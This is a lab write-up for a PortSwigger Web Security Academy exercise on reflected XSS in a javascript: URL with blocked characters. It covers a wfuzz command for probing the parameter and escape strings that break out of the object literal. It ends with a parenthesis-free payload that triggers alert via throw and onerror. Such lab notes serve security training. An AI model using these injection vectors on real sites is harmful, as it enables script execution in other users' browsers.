---
title: "XSS in a JavaScript URL with Limited Characters | PortSwigger"
description: >-
  XSS in a JavaScript URL with Limited Characters notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS in a JavaScript URL with Limited Characters

### Reflected XSS in a JavaScript URL with Some Characters Blocked

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-JavaScript-URL-some-characters-blocked" %}

#### Objective

Using a reflected XSS vulnerability in a `JavaScript:` URL to show `alert` containing the `1337` string (the `1337` string must be present somewhere in the message).

The application reflects our entry in a JavaScript URL. At first glance the challenge seems simple, but the application filters certain characters to prevent XSS attacks. We must find a way to escape the JavaScript context despite these restrictions and trigger `alert(...)` containing `1337`.

<figure><img src="../../.gitbook/assets/image (380).png" alt=""><figcaption></figcaption></figure>

#### Observed Source Code Analysis

In the source code you can find the following link:

{% code overflow="wrap" %}
```javascript
<a href="javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d1'}).finally(_ => window.location = '/')">Back to Blog</a>
```
{% endcode %}

After decoding URL you get:

{% code overflow="wrap" %}
```javascript
<a href="javascript:fetch('/analytics', {method:'post',body:'/post?postId=1'}).finally(_ => window.location = '/')">Back to Blog</a>
```
{% endcode %}

Click  Back to Blog  executes this JavaScript URL. By intercepting the request, we see that a call is made to `/analytics`. The `postId` parameter is taken from the URL (`/post?postId=...`) and reflected in the body of the analytics query.

<figure><img src="../../.gitbook/assets/image (381).png" alt=""><figcaption></figcaption></figure>

#### First Attempt — Parsing Break

<figure><img src="../../.gitbook/assets/image (382).png" alt="" width="563"><figcaption></figcaption></figure>

By injecting a single apostrophe the parsing is broken (ID becomes invalid):

```javascript
2'},{x:'
```

The apostrophe breaks the structure, which shows that the value is inserted in a context where quotas have an impact.

<figure><img src="../../.gitbook/assets/image (383).png" alt="" width="563"><figcaption></figcaption></figure>

#### Fuzzing Special Characters

We quickly tested which special characters produce a valid response (with `wfuzz` and the `special-chars.txt` list). Example command used:

{% code overflow="wrap" %}
```bash
wfuzz -c -w /usr/share/SecLists/Fuzzing/special-chars.txt 'https://0a530041036b803fbb5cd40a009500a8.web-security-academy.net/post?postId=2FUZZ%27},{x:%27'
```
{% endcode %}

The results show that `&` and `#` produce a 200 code — they are accepted by the parser and allow to insert sequences that properly close the structure.

<figure><img src="../../.gitbook/assets/image (384).png" alt="" width="563"><figcaption></figcaption></figure>

Observed interpretation:

```javascript
post?postId=2&
```

<figure><img src="../../.gitbook/assets/image (385).png" alt=""><figcaption></figcaption></figure>

#### Construction of Escape Vector

By properly closing the value and inserting code, you can obtain:

```javascript
post?postId=2&'},{x:''
```

<figure><img src="../../.gitbook/assets/image (386).png" alt=""><figcaption></figcaption></figure>

Here `x` remains empty and syntax is accepted.

Then we try to add a `alert` directly:

```javascript
post?postId=2&'},alert(1),{x:''
```

But `()` parentheses from `alert(1)` are removed by the filter — so you have to bypass the obligation to use `()`.

<figure><img src="../../.gitbook/assets/image (387).png" alt=""><figcaption></figcaption></figure>

#### Contouring without Parentheses

One escapes the use of parentheses and uses more creative JavaScript expressions to invoke `alert` with `1337` in output. The final payload used is:

```javascript
2&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window%2b'',{x:'
```

<figure><img src="../../.gitbook/assets/image (388).png" alt=""><figcaption></figcaption></figure>
